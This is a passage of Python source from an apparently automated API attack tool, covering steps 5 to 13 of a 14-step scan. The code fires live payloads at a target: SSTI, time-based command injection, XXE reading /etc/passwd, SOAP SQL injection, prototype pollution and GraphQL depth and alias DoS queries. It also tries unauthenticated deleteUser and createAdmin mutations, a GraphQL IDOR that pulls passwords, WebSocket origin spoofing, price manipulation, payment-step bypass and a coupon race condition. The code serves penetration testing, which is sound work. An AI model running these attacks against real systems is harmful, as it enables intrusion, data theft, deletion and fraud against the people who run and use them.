                resp2 = _post(
                    url,
                    json={"name": payload},
                    headers={"Content-Type": "application/json"},
                    timeout=8,
                )
                if resp2 and "49" in resp2.text:
                    findings.append({
                        "type":    "SSTI",
                        "url":     url,
                        "payload": payload,
                        "method":  "POST",
                        "detail":  "Evaluated expression found in response",
                    })
                    log(f"SSTI POST: {url}", level="ok")

            # Command injection (timing-based only — no OOB)
            for payload in INJECTION_PAYLOADS["cmdi"]:
                if "sleep" in payload:
                    t0 = time.time()
                    _get(url + f"?cmd={payload}", timeout=12)
                    elapsed = time.time() - t0
                    if elapsed >= 4.5:
                        findings.append({
                            "type":    "Command Injection - Time Based",
                            "url":     url + f"?cmd={payload}",
                            "payload": payload,
                            "elapsed": elapsed,
                        })
                        log(f"CMDi: {url}", level="ok")

            # XXE
            resp_xxe = _post(
                url,
                data=xxe_payload,
                headers={"Content-Type": "application/xml"},
                timeout=10,
            )
            if resp_xxe:
                if "root:x:0" in resp_xxe.text or "daemon" in resp_xxe.text or "/bin/bash" in resp_xxe.text:
                    findings.append({
                        "type":   "XXE",
                        "url":    url,
                        "detail": "File read via XXE — /etc/passwd in response",
                    })
                    log(f"XXE: {url}", level="ok")

        recon["injection_findings"] = findings
        log(f"Injection testing: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 6 — Rate limiting + Mass assignment                           #
    # ------------------------------------------------------------------ #

    def _step6_rate_mass(self, recon: dict) -> dict:
        section("[6/14] Rate Limiting + Mass Assignment")

        # Rate limiting probe
        rate_limit_results: dict[str, Any] = {}

        target_endpoint = (
            recon["discovered_endpoints"][0]["url"]
            if recon["discovered_endpoints"]
            else recon["target"]
        )

        log(f"Rate limit probe: {target_endpoint} × {RATE_LIMIT_PROBE_COUNT}", level="info")
        statuses = []
        rate_headers_seen: dict[str, str] = {}
        for i in range(RATE_LIMIT_PROBE_COUNT):
            resp = _get(target_endpoint, timeout=8)
            if resp:
                statuses.append(resp.status_code)
                for rh in RATE_LIMIT_HEADERS:
                    val = resp.headers.get(rh)
                    if val:
                        rate_headers_seen[rh] = val
            time.sleep(0.05)

        rate_limit_results["endpoint"]        = target_endpoint
        rate_limit_results["statuses"]         = statuses
        rate_limit_results["rate_limit_headers"]= rate_headers_seen
        rate_limit_results["rate_limited"]     = any(s == 429 for s in statuses)
        rate_limit_results["no_rate_limit"]    = not rate_limit_results["rate_limited"] and not rate_headers_seen
        recon["rate_limit"] = rate_limit_results

        if rate_limit_results["no_rate_limit"]:
            log(f"No rate limiting detected on {target_endpoint}", level="ok")
        else:
            log(f"Rate limit headers: {rate_headers_seen}", level="info")

        # Mass assignment
        mass_findings: list[dict] = []
        post_endpoints = [
            ep for ep in recon["discovered_endpoints"]
            if ep.get("url") and any(
                p in ep.get("url", "")
                for p in ("/register", "/user", "/profile", "/account", "/update", "/create")
            )
        ][:10]

        for ep in post_endpoints:
            url = ep.get("url", "")
            # Normal request
            normal_body = {"username": "testuser", "email": "test@example.com", "password": "Test1234!"}
            resp_normal = _post(url, json=normal_body, timeout=8)
            if not resp_normal:
                continue

            # Mass assignment attempt — inject elevated fields
            for field in MASS_ASSIGN_FIELDS:
                elevated_body = {**normal_body, field: True}
                resp_elevated = _post(url, json=elevated_body, timeout=8)
                if resp_elevated:
                    # If the elevated field is reflected in the response, flag it
                    if field in resp_elevated.text and resp_elevated.status_code in (200, 201):
                        mass_findings.append({
                            "url":    url,
                            "field":  field,
                            "detail": f"Field '{field}' reflected in response (status {resp_elevated.status_code})",
                        })
                        log(f"Mass assignment: {url} — {field}", level="ok")
                        break

        recon["mass_assignment"] = mass_findings

        # HTTP verb tampering
        verb_findings: list[dict] = []
        get_only_endpoints = [
            ep for ep in recon["discovered_endpoints"]
            if ep.get("status") == 200
        ][:10]

        for ep in get_only_endpoints:
            url = ep.get("url", "")
            for method, fn in [("PUT", _put), ("DELETE", _delete), ("PATCH", _patch)]:
                resp = fn(url, json={}, timeout=8)
                if resp and resp.status_code not in (405, 501, 404, 403):
                    verb_findings.append({
                        "url":    url,
                        "method": method,
                        "status": resp.status_code,
                        "detail": f"Unexpected status {resp.status_code} for {method} — endpoint may accept writes",
                    })
                    log(f"Verb tampering: {method} {url} → {resp.status_code}", level="ok")

        recon["verb_tampering"] = verb_findings
        log(f"Rate limit: {rate_limit_results['rate_limited']}, mass assignment: {len(mass_findings)}, verb: {len(verb_findings)}", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 7 — Security headers + CORS                                   #
    # ------------------------------------------------------------------ #

    def _step7_headers_cors(self, target: str, recon: dict) -> dict:
        section("[7/14] Security Headers + CORS")

        headers_summary: dict[str, dict] = {}
        cors_issues:     list[dict]      = []
        error_leakage:   list[dict]      = []

        endpoints_to_check = (
            [ep.get("url") for ep in recon["discovered_endpoints"] if ep.get("url")][:10]
            + [target]
        )

        evil_origin = "https://evil.com"

        for url in endpoints_to_check:
            resp = _get(url, timeout=10)
            if not resp:
                continue

            # Security headers
            missing: list[str] = []
            present: dict[str, str] = {}
            for h in SECURITY_HEADERS:
                val = resp.headers.get(h)
                if val:
                    present[h] = val
                else:
                    missing.append(h)
            headers_summary[url] = {"present": present, "missing": missing}
            if missing:
                log(f"Missing headers @ {url}: {missing}", level="info")

            # CORS check
            resp_cors = _get(url, headers={"Origin": evil_origin}, timeout=10)
            if resp_cors:
                acao = resp_cors.headers.get("Access-Control-Allow-Origin", "")
                acac = resp_cors.headers.get("Access-Control-Allow-Credentials", "")
                if acao in (evil_origin, "*") or (acao and "evil" in acao.lower()):
                    cors_issues.append({
                        "url":  url,
                        "ACAO": acao,
                        "ACAC": acac,
                    })
                    log(f"CORS issue: {url} → ACAO={acao}", level="ok")

            # Error response leakage — probe 404
            parsed_url = urlparse(url)
            error_url = f"{parsed_url.scheme}://{parsed_url.netloc}/hunter_probe_nonexistent_{int(time.time())}"
            resp_err = _get(error_url, timeout=8)
            if resp_err:
                body = resp_err.text
                leakage_indicators = [
                    "stack trace", "traceback", "exception in thread",
                    "at com.", "at org.", "at java.", "at net.",
                    "System.Exception", "NullPointerException",
                    "Traceback (most recent call last)",
                    "Warning: include", "Warning: require",
                    "root:", "/var/www", "/home/", "/usr/",
                    "DB_PASSWORD", "database_password",
                ]
                for indicator in leakage_indicators:
                    if indicator.lower() in body.lower():
                        error_leakage.append({
                            "url":       error_url,
                            "indicator": indicator,
                            "snippet":   body[:200],
                        })
                        log(f"Error leakage: {error_url} — '{indicator}'", level="ok")
                        break

        recon["security_headers"] = headers_summary
        recon["cors_issues"]      = cors_issues
        recon["error_leakage"]    = error_leakage
        log(
            f"Headers: {len(headers_summary)} checked, CORS: {len(cors_issues)} issues, "
            f"leakage: {len(error_leakage)} endpoints",
            level="ok",
        )
        return recon

    # ------------------------------------------------------------------ #
    #  Step 8 — Nuclei API scan                                           #
    # ------------------------------------------------------------------ #

    def _step8_nuclei(self, recon: dict) -> dict:
        section("[8/14] Nuclei API Scan")

        if not _cmd_exists("nuclei"):
            log("nuclei not found — skipping", level="warn")
            return recon

        targets = list(dict.fromkeys(
            [ep.get("url") for ep in recon["discovered_endpoints"] if ep.get("url")]
            + [recon["target"]]
        ))[:30]

        if not targets:
            log("No targets for nuclei", level="warn")
            return recon

        targets_file = _tmp_write("", targets)
        log(f"nuclei API scan on {len(targets)} endpoints …", level="info")

        raw = _run(
            f"nuclei -l {targets_file} "
            f"-t api/ -t exposures/ -t miscellaneous/ "
            f"-severity critical,high,medium "
            f"-silent -json -no-interactsh",
            timeout=600,
        )

        findings: list[dict] = []
        for line in raw.splitlines():
            try:
                obj = json.loads(line.strip())
                findings.append({
                    "template":    obj.get("template-id", ""),
                    "severity":    obj.get("info", {}).get("severity", ""),
                    "name":        obj.get("info", {}).get("name", ""),
                    "url":         obj.get("matched-at", ""),
                    "description": obj.get("info", {}).get("description", ""),
                })
            except Exception:
                continue

        recon["nuclei_findings"] = findings
        log(f"nuclei: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 9 — BFLA + API versioning                                     #
    # ------------------------------------------------------------------ #

    def _step9_bfla_versioning(self, target: str, recon: dict) -> dict:
        section("[9/14] BFLA + API Versioning")

        findings: list[dict] = []
        base = _base_url(target)

        # Collect any auth token found during earlier steps
        auth_token: str = ""
        for jwt in recon.get("jwt_issues", []):
            t = jwt.get("token", "")
            if t:
                auth_token = t.rstrip(".")
                break
        for ak in recon.get("api_keys", []):
            if ak.get("value"):
                auth_token = ak["value"]
                break

        auth_headers: dict[str, str] = {}
        if auth_token:
            auth_headers["Authorization"] = f"Bearer {auth_token}"

        # --- Test admin/privileged endpoints with any available token ---
        log("Probing privileged endpoints for BFLA …", level="info")
        for path in BFLA_ADMIN_PATHS:
            url = base + path
            resp = _get(url, headers=auth_headers if auth_headers else {}, timeout=8)
            if resp and resp.status_code == 200:
                findings.append({
                    "type":     "BFLA - Privileged endpoint accessible",
                    "url":      url,
                    "status":   200,
                    "severity": "CRITICAL",
                    "detail":   "Admin/privileged endpoint returned 200 (expected 403/404)",
                })
                log(f"BFLA CRITICAL: {url} → 200", level="ok")

        # --- API versioning attack ---
        # Find if any v2 endpoint was discovered
        v2_endpoints = [
            ep["url"] for ep in recon["discovered_endpoints"]
            if ep.get("url") and "/api/v2/" in ep["url"]
        ]
        if v2_endpoints:
            log("API versioning attack: probing older versions …", level="info")
            sample_v2 = v2_endpoints[0]
            for old_prefix in API_VERSION_PREFIXES:
                old_url = re.sub(r"/api/v\d+/", old_prefix, sample_v2, count=1)
                if old_url == sample_v2:
                    continue
                resp_v2  = _get(sample_v2, timeout=8)
                resp_old = _get(old_url, timeout=8)
                if resp_old and resp_v2:
                    same_status = resp_old.status_code == resp_v2.status_code
                    len_diff    = abs(len(resp_old.text) - len(resp_v2.text))
                    if resp_old.status_code not in (404, 400) and (not same_status or len_diff > 50):
                        findings.append({
                            "type":     "API Versioning - Different behavior on old version",
                            "url":      old_url,
                            "v2_url":   sample_v2,
                            "status":   resp_old.status_code,
                            "severity": "HIGH",
                            "detail":   f"Old version {old_prefix} returned {resp_old.status_code} vs v2 {resp_v2.status_code}; len diff={len_diff}",
                        })
                        log(f"API versioning HIGH: {old_url} → {resp_old.status_code}", level="ok")

        # --- HTTP verb tunneling ---
        log("Testing HTTP verb tunneling …", level="info")
        tunnel_targets = [
            ep["url"] for ep in recon["discovered_endpoints"]
            if ep.get("status") in (200, 201, 403)
        ][:5]
        if not tunnel_targets:
            tunnel_targets = [base + "/api/v1/users"]

        verb_override_headers = [
            {"X-HTTP-Method-Override": "DELETE"},
            {"X-Method-Override": "PUT"},
        ]
        for turl in tunnel_targets:
            for override_hdr in verb_override_headers:
                resp = _post(turl, json={}, headers={**override_hdr, "Content-Type": "application/json"}, timeout=8)
                if resp and resp.status_code not in (405, 501, 404, 400, 403):
                    findings.append({
                        "type":     "HTTP Verb Tunneling",
                        "url":      turl,
                        "header":   list(override_hdr.items())[0],
                        "status":   resp.status_code,
                        "severity": "HIGH",
                        "detail":   f"Verb override header accepted — status {resp.status_code}",
                    })
                    log(f"Verb tunnel HIGH: {list(override_hdr.keys())[0]} on {turl} → {resp.status_code}", level="ok")

            # Test _method=DELETE in POST body
            resp_m = _post(turl, data={"_method": "DELETE"}, timeout=8)
            if resp_m and resp_m.status_code not in (405, 501, 404, 400, 403):
                findings.append({
                    "type":     "HTTP Verb Tunneling (_method param)",
                    "url":      turl,
                    "status":   resp_m.status_code,
                    "severity": "HIGH",
                    "detail":   f"_method=DELETE accepted in POST body — status {resp_m.status_code}",
                })
                log(f"Verb tunnel _method HIGH: {turl} → {resp_m.status_code}", level="ok")

        recon["bfla_findings"] = findings
        log(f"BFLA/versioning: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 10 — Extended GraphQL testing                                  #
    # ------------------------------------------------------------------ #

    def _step10_graphql_advanced(self, target: str, recon: dict) -> dict:
        section("[10/14] Extended GraphQL Testing")

        adv: dict[str, Any] = {
            "depth_dos":          False,
            "field_count_dos":    False,
            "alias_batching":     False,
            "subscription_noauth": False,
            "unauth_mutations":   [],
            "dangerous_mutations": [],
            "graphql_idor":       [],
        }

        gql_endpoints = recon.get("graphql", {}).get("endpoints", [])
        if not gql_endpoints:
            base = _base_url(target)
            gql_endpoints = [base + "/graphql", base + "/api/graphql"]

        for gql_url in gql_endpoints[:3]:
            # --- Query depth DoS (15 levels deep) ---
            depth_query = "{user{" + "friends{" * 14 + "id name" + "}" * 14 + "}}"
            resp_depth = _post(
                gql_url,
                json={"query": depth_query},
                headers={"Content-Type": "application/json"},
                timeout=20,
            )
            if resp_depth and resp_depth.status_code == 200:
                try:
                    data = resp_depth.json()
                    if "data" in data and "errors" not in data:
                        adv["depth_dos"] = True
                        log(f"GraphQL depth DoS (15 levels): no limit at {gql_url} — MEDIUM", level="ok")
                except Exception:
                    pass

            # --- Field count DoS (100 duplicate fields) ---
            dup_fields = " ".join(["id"] * 100)
            field_query = "{user{" + dup_fields + "}}"
            resp_field = _post(
                gql_url,
                json={"query": field_query},
                headers={"Content-Type": "application/json"},
                timeout=15,
            )
            if resp_field and resp_field.status_code == 200:
                try:
                    data = resp_field.json()
                    if "data" in data:
                        adv["field_count_dos"] = True
                        log(f"GraphQL field count DoS (100 dups): no limit at {gql_url} — MEDIUM", level="ok")
                except Exception:
                    pass

            # --- Alias-based batching limit bypass (50 aliases) ---
            aliases = " ".join([f"a{i}:user(id:{i}){{id}}" for i in range(1, 51)])
            alias_query = "{" + aliases + "}"
            resp_alias = _post(
                gql_url,
                json={"query": alias_query},
                headers={"Content-Type": "application/json"},
                timeout=20,
            )
            if resp_alias and resp_alias.status_code == 200:
                try:
                    data = resp_alias.json()
                    if "data" in data:
                        adv["alias_batching"] = True
                        log(f"GraphQL alias batching (50 aliases): no limit at {gql_url} — MEDIUM", level="ok")
                except Exception:
                    pass

            # --- Subscription endpoint without auth ---
            parsed = urlparse(gql_url)
            ws_scheme = "wss" if parsed.scheme == "https" else "ws"
            ws_url = f"{ws_scheme}://{parsed.netloc}{parsed.path}"
            # Check if endpoint mentions websocket in response headers
            resp_ws_check = _get(gql_url, headers={"Upgrade": "websocket", "Connection": "Upgrade"}, timeout=8)
            if resp_ws_check and resp_ws_check.status_code in (101, 200, 400):
                adv["subscription_noauth"] = True
                log(f"GraphQL subscription endpoint may be accessible: {ws_url} — HIGH", level="ok")

            # --- Test mutations without auth ---
            schema_data = recon.get("graphql", {}).get("introspection_data")
            dangerous_mutation_names = ["deleteUser", "createAdmin", "resetPassword", "deleteAccount", "createUser"]
            if schema_data:
                try:
                    schema_str = json.dumps(schema_data)
                    for mut_name in dangerous_mutation_names:
                        if mut_name in schema_str:
                            adv["dangerous_mutations"].append(mut_name)
                            # Attempt unauthenticated execution
                            mut_query = f'mutation {{ {mut_name}(id: "1") {{ id }} }}'
                            resp_mut = _post(
                                gql_url,
                                json={"query": mut_query},
                                headers={"Content-Type": "application/json"},
                                timeout=10,
                            )
                            if resp_mut and resp_mut.status_code == 200:
                                try:
                                    mut_data = resp_mut.json()
                                    if "data" in mut_data and mut_data["data"] is not None:
                                        adv["unauth_mutations"].append({
                                            "mutation": mut_name,
                                            "url":      gql_url,
                                            "detail":   "Executed without authentication — CRITICAL",
                                        })
                                        log(f"GraphQL unauth mutation CRITICAL: {mut_name} at {gql_url}", level="ok")
                                except Exception:
                                    pass
                except Exception:
                    pass

            # --- IDOR via GraphQL ---
            idor_query = '{"query":"{user(id:\\"2\\"){email password}}"}'
            resp_idor = _post(
                gql_url,
                data=idor_query,
                headers={"Content-Type": "application/json"},
                timeout=10,
            )
            if resp_idor and resp_idor.status_code == 200:
                try:
                    idor_data = resp_idor.json()
                    if "data" in idor_data and idor_data.get("data", {}).get("user"):
                        adv["graphql_idor"].append({
                            "url":    gql_url,
                            "query":  "user(id:2){email password}",
                            "detail": "User data returned — IDOR via GraphQL",
                        })
                        log(f"GraphQL IDOR: user ID 2 data returned at {gql_url}", level="ok")
                except Exception:
                    pass

        recon["graphql_advanced"] = adv
        log(
            f"GraphQL advanced: depth_dos={adv['depth_dos']}, field_dos={adv['field_count_dos']}, "
            f"alias={adv['alias_batching']}, unauth_mutations={len(adv['unauth_mutations'])}, "
            f"dangerous={adv['dangerous_mutations']}",
            level="ok",
        )
        return recon

    # ------------------------------------------------------------------ #
    #  Step 11 — WebSocket security testing                               #
    # ------------------------------------------------------------------ #

    def _step11_websocket(self, target: str, recon: dict) -> dict:
        section("[11/14] WebSocket Security Testing")

        ws_findings: list[dict] = []
        base = _base_url(target)

        # --- Find WebSocket endpoints ---
        ws_candidates: list[str] = []

        # Check discovered endpoint URLs for ws:// wss:// patterns
        for ep in recon["discovered_endpoints"]:
            url = ep.get("url", "")
            if url.startswith("ws://") or url.startswith("wss://"):
                ws_candidates.append(url)

        # Check if any HTTP endpoint source text referenced WebSocket
        # Also probe common ws paths derived from the base
        parsed_base = urlparse(base)
        ws_base_scheme = "wss" if parsed_base.scheme == "https" else "ws"
        ws_base = f"{ws_base_scheme}://{parsed_base.netloc}"

        common_ws_paths = ["/ws", "/websocket", "/socket", "/cable", "/sockjs", "/socket.io"]
        for path in common_ws_paths:
            ws_candidates.append(ws_base + path)

        # Check long-polling / SSE fallback endpoints
        sse_paths = ["/comet", "/push", "/sse", "/events", "/stream", "/live"]
        sse_findings: list[dict] = []
        for path in sse_paths:
            url = base + path
            resp = _get(url, timeout=8)
            if resp and resp.status_code in (200, 206):
                ct = resp.headers.get("Content-Type", "")
                if "text/event-stream" in ct or "chunked" in resp.headers.get("Transfer-Encoding", "").lower():
                    # Check if auth required
                    resp_noauth = _get(url, headers={"Authorization": "invalid"}, timeout=8)
                    if resp_noauth and resp_noauth.status_code in (200, 206):
                        sse_findings.append({
                            "type":     "SSE/Long-poll endpoint without auth",
                            "url":      url,
                            "severity": "MEDIUM",
                            "detail":   f"Content-Type: {ct} — accessible without valid auth",
                        })
                        log(f"SSE no-auth MEDIUM: {url}", level="ok")

        ws_findings.extend(sse_findings)

        # --- Attempt WebSocket connection tests using websocket-client if available ---
        try:
            import websocket as _ws_lib  # type: ignore
            _has_ws_lib = True
        except ImportError:
            _has_ws_lib = False
            log("websocket-client not installed — WebSocket connection tests skipped", level="warn")

        for ws_url in ws_candidates[:5]:
            if _has_ws_lib:
                # Test without auth
                try:
                    import websocket as _wsc
                    ws = _wsc.WebSocket()
                    ws.settimeout(5)
                    ws.connect(ws_url)
                    ws_findings.append({
                        "type":     "WebSocket accepted without authentication",
                        "url":      ws_url,
                        "severity": "HIGH",
                        "detail":   "Connected without any auth headers",
                    })
                    log(f"WebSocket no-auth HIGH: {ws_url}", level="ok")

                    # Test CSRF — evil origin
                    try:
                        ws2 = _wsc.WebSocket()
                        ws2.settimeout(5)
                        ws2.connect(ws_url, header={"Origin": "https://evil.com"})
                        ws_findings.append({
                            "type":     "WebSocket CSRF — evil Origin accepted",
                            "url":      ws_url,
                            "severity": "HIGH",
                            "detail":   "Connection accepted with Origin: https://evil.com",
                        })
                        log(f"WebSocket CSRF HIGH: {ws_url}", level="ok")
                        ws2.close()
                    except Exception:
                        pass

                    # Test message injection
                    for msg in [
                        '{"action":"admin_command","cmd":"id"}',
                        "A" * 65536,
                        '{"__proto__":{"isAdmin":true}}',
                        "<script>alert(1)</script>",
                    ]:
                        try:
                            ws.send(msg)
                            resp_msg = ws.recv()
                            if resp_msg and ("error" not in resp_msg.lower()):
                                ws_findings.append({
                                    "type":     "WebSocket message accepted without validation",
                                    "url":      ws_url,
                                    "payload":  msg[:80],
                                    "severity": "MEDIUM",
                                    "detail":   f"Response: {resp_msg[:100]}",
                                })
                                log(f"WebSocket message injection MEDIUM: {ws_url}", level="ok")
                                break
                        except Exception:
                            break

                    ws.close()
                except Exception:
                    pass
            else:
                # Without websocket-client, just note the candidate
                ws_findings.append({
                    "type":   "WebSocket endpoint candidate — manual test required",
                    "url":    ws_url,
                    "severity": "INFO",
                    "detail": "Install websocket-client for automated testing",
                })

        recon["websocket_findings"] = ws_findings
        log(f"WebSocket testing: {len(ws_findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 12 — SOAP / gRPC detection + testing                          #
    # ------------------------------------------------------------------ #

    def _step12_soap_grpc(self, target: str, recon: dict) -> dict:
        section("[12/14] SOAP / gRPC Testing")

        findings: list[dict] = []
        base = _base_url(target)
        parsed = urlparse(base)
        host = parsed.hostname or parsed.netloc

        # --- SOAP detection ---
        soap_paths = ["?wsdl", "?WSDL", "/service.asmx", "/ws", "/soap", "/RPC2"]
        wsdl_found: str = ""
        for path in soap_paths:
            url = base + path if not path.startswith("?") else base + "/" + path
            resp = _get(url, timeout=10)
            if resp and resp.status_code == 200:
                body_lower = resp.text.lower()
                if "wsdl" in body_lower or "definitions" in body_lower or "xml" in resp.headers.get("Content-Type", "").lower():
                    wsdl_found = url
                    findings.append({
                        "type":     "SOAP WSDL exposed",
                        "url":      url,
                        "severity": "MEDIUM",
                        "detail":   "WSDL file accessible — enumerates all SOAP operations",
                    })
                    log(f"SOAP WSDL found: {url} — MEDIUM", level="ok")
                    break

        # --- SOAP injection ---
        if wsdl_found or any("soap" in ep.get("url", "").lower() for ep in recon["discovered_endpoints"]):
            soap_target = wsdl_found or next(
                (ep["url"] for ep in recon["discovered_endpoints"] if "soap" in ep.get("url", "").lower()),
                base + "/soap"
            )
            # Structural injection
            soap_struct_payload = (
                '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                '<soap:Body></soap:Body></soap:Envelope></soap:Body></soap:Envelope>'
            )
            resp_soap = _post(soap_target, data=soap_struct_payload, headers={"Content-Type": "text/xml"}, timeout=10)
            if resp_soap and resp_soap.status_code in (200, 500):
                if "fault" in resp_soap.text.lower() or "exception" in resp_soap.text.lower():
                    findings.append({
                        "type":     "SOAP structural injection — fault triggered",
                        "url":      soap_target,
                        "severity": "MEDIUM",
                        "detail":   "SOAP Fault returned on malformed envelope",
                    })

            # SQLi in SOAP param
            soap_sqli_payload = (
                '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                "<soap:Body><GetUser><id>' OR '1'='1</id></GetUser></soap:Body></soap:Envelope>"
            )
            resp_sqli = _post(soap_target, data=soap_sqli_payload, headers={"Content-Type": "text/xml"}, timeout=10)
            if resp_sqli:
                body_l = resp_sqli.text.lower()
                if any(ind in body_l for ind in ["sql", "ora-", "mysql", "syntax error"]):
                    findings.append({
                        "type":     "SOAP SQLi",
                        "url":      soap_target,
                        "severity": "CRITICAL",
                        "detail":   "SQL error in SOAP response — injection possible",
                    })
                    log(f"SOAP SQLi CRITICAL: {soap_target}", level="ok")

            # XXE in SOAP body
            soap_xxe_payload = (
                '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                "<soap:Body><data>&xxe;</data></soap:Body></soap:Envelope>"
            )
            resp_xxe = _post(soap_target, data=soap_xxe_payload, headers={"Content-Type": "text/xml"}, timeout=10)
            if resp_xxe and ("root:x:0" in resp_xxe.text or "daemon" in resp_xxe.text):
                findings.append({
                    "type":     "SOAP XXE",
                    "url":      soap_target,
                    "severity": "CRITICAL",
                    "detail":   "/etc/passwd content in SOAP response",
                })
                log(f"SOAP XXE CRITICAL: {soap_target}", level="ok")

        # --- gRPC detection ---
        # Check if port 50051 is open or Content-Type: application/grpc appears
        grpc_port = 50051
        grpc_detected = False

        # Check discovered endpoints for grpc content-type
        for ep in recon["discovered_endpoints"][:20]:
            ep_url = ep.get("url", "")
            resp = _get(ep_url, timeout=6)
            if resp and "application/grpc" in resp.headers.get("Content-Type", ""):
                grpc_detected = True
                findings.append({
                    "type":     "gRPC endpoint detected",
                    "url":      ep_url,
                    "severity": "INFO",
                    "detail":   "Content-Type: application/grpc in response",
                })
                log(f"gRPC detected: {ep_url}", level="ok")
                break

        # gRPC reflection check via grpcurl
        if _cmd_exists("grpcurl"):
            grpc_host = f"{host}:{grpc_port}"
            out_refl = _run(f"grpcurl -plaintext {grpc_host} list", timeout=15)
            if out_refl and "Failed" not in out_refl and "error" not in out_refl.lower():
                grpc_detected = True
                findings.append({
                    "type":     "gRPC reflection enabled",
                    "url":      f"grpc://{grpc_host}",
                    "severity": "HIGH",
                    "detail":   f"grpcurl list returned: {out_refl[:300]}",
                })
                log(f"gRPC reflection HIGH: {grpc_host}", level="ok")

            # Check gRPC without TLS
            out_plain = _run(f"grpcurl -plaintext {host}:50051 list", timeout=10)
            if out_plain and "Failed" not in out_plain and "error" not in out_plain.lower():
                findings.append({
                    "type":     "gRPC without TLS",
                    "url":      f"grpc://{host}:50051",
                    "severity": "HIGH",
                    "detail":   "gRPC service accessible on plaintext port 50051",
                })
                log(f"gRPC no TLS HIGH: {host}:50051", level="ok")
        else:
            log("grpcurl not found — gRPC reflection check skipped", level="warn")

        recon["soap_grpc_findings"] = findings
        log(f"SOAP/gRPC: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 13 — Deserialization + business logic                         #
    # ------------------------------------------------------------------ #

    def _step13_deserialization_business(self, target: str, recon: dict) -> dict:
        section("[13/14] Deserialization + Business Logic")

        findings: list[dict] = []
        base = _base_url(target)

        # --- Deserialization indicators ---
        deser_endpoints = [ep for ep in recon["discovered_endpoints"] if ep.get("url")][:20]
        for ep in deser_endpoints:
            url = ep.get("url", "")
            resp = _get(url, timeout=8)
            if not resp:
                continue

            ct = resp.request.headers.get("Content-Type", "") if resp.request else ""
            # Check if any param contains base64 that could be serialized object
            import base64 as _b64
            body_text = resp.text or ""
            # Look for Java serialization magic bytes rO0 (base64 of 0xACED)
            if "rO0" in body_text or "rO0AB" in body_text:
                findings.append({
                    "type":     "Java deserialization object detected",
                    "url":      url,
                    "severity": "HIGH",
                    "detail":   "Base64-encoded Java serialized object (rO0) found in response",
                })
                log(f"Java deser HIGH: {url}", level="ok")

        # --- Prototype pollution ---
        proto_payloads = [
            {"__proto__": {"isAdmin": True}},
            {"constructor": {"prototype": {"isAdmin": True}}},
        ]
        proto_targets = [
            ep["url"] for ep in recon["discovered_endpoints"]
            if ep.get("status") in (200, 201) and ep.get("url")
        ][:10]
        if not proto_targets:
            proto_targets = [base + "/api/v1/users", base + "/api/users"]

        for url in proto_targets:
            for payload in proto_payloads:
                resp = _post(url, json=payload, headers={"Content-Type": "application/json"}, timeout=8)
                if resp and resp.status_code in (200, 201):
                    resp_text = resp.text
                    if '"isAdmin":true' in resp_text or '"isAdmin": true' in resp_text:
                        findings.append({
                            "type":     "Prototype Pollution",
                            "url":      url,
                            "payload":  str(payload),
                            "severity": "HIGH",
                            "detail":   "isAdmin:true reflected in response — prototype pollution likely",
                        })
                        log(f"Prototype pollution HIGH: {url}", level="ok")

        # --- Business logic: price/amount/quantity manipulation ---
        business_endpoints = [
            ep for ep in recon["discovered_endpoints"]
            if ep.get("url") and any(
                kw in ep.get("url", "").lower()
                for kw in ("price", "amount", "quantity", "discount", "order", "cart", "payment", "checkout")
            )
        ][:10]

        for ep in business_endpoints:
            url = ep.get("url", "")
            test_values = [
                {"price": -1}, {"amount": -1}, {"quantity": -1},
                {"price": 0}, {"amount": 0}, {"quantity": 0},
                {"price": 999999999}, {"amount": 999999999},
                {"price": 0.001}, {"amount": -0.01},
            ]
            for body in test_values:
                resp = _post(url, json=body, headers={"Content-Type": "application/json"}, timeout=8)
                if resp and resp.status_code in (200, 201):
                    resp_text = resp.text.lower()
                    if any(kw in resp_text for kw in ("success", "order", "confirm", "paid", "complete")):
                        findings.append({
                            "type":     "Business Logic — Price/Amount Manipulation",
                            "url":      url,
                            "payload":  str(body),
                            "severity": "CRITICAL",
                            "detail":   f"Negative/zero/extreme value accepted — status {resp.status_code}",
                        })
                        log(f"Business logic CRITICAL: {url} with {body}", level="ok")
                        break

        # --- Parameter pollution ---
        for ep in business_endpoints[:5]:
            url = ep.get("url", "")
            # Send duplicate parameters
            resp = _post(
                url,
                data="amount=100&amount=1",
                headers={"Content-Type": "application/x-www-form-urlencoded"},
                timeout=8,
            )
            if resp and resp.status_code in (200, 201):
                findings.append({
                    "type":     "HTTP Parameter Pollution",
                    "url":      url,
                    "severity": "MEDIUM",
                    "detail":   "amount=100&amount=1 accepted — which value is used is ambiguous",
                })
                log(f"Parameter pollution MEDIUM: {url}", level="ok")

        # --- Workflow bypass: skip payment step ---
        confirm_ep = next(
            (ep["url"] for ep in recon["discovered_endpoints"] if "/order/confirm" in ep.get("url", "")),
            None
        )
        if confirm_ep:
            resp_skip = _post(confirm_ep, json={"order_id": "1"}, headers={"Content-Type": "application/json"}, timeout=8)
            if resp_skip and resp_skip.status_code in (200, 201):
                findings.append({
                    "type":     "Business Logic — Payment Step Skip",
                    "url":      confirm_ep,
                    "severity": "CRITICAL",
                    "detail":   "/order/confirm accessible without /order/pay — payment bypass",
                })
                log(f"Payment bypass CRITICAL: {confirm_ep}", level="ok")

        # --- Race condition: concurrent coupon redemption ---
        coupon_ep = next(
            (ep["url"] for ep in recon["discovered_endpoints"]
             if any(kw in ep.get("url", "").lower() for kw in ("coupon", "promo", "redeem", "voucher"))),
            None
        )
        if coupon_ep:
            log(f"Race condition test on {coupon_ep} (20 concurrent requests) …", level="info")
            success_count = 0
            with ThreadPoolExecutor(max_workers=20) as pool:
                futures = [
                    pool.submit(_post, coupon_ep, json={"code": "TESTCOUPON"}, timeout=8)
                    for _ in range(20)
                ]
                for fut in as_completed(futures):
                    try:
                        r = fut.result()
                        if r and r.status_code in (200, 201):
                            success_count += 1
                    except Exception:
                        pass
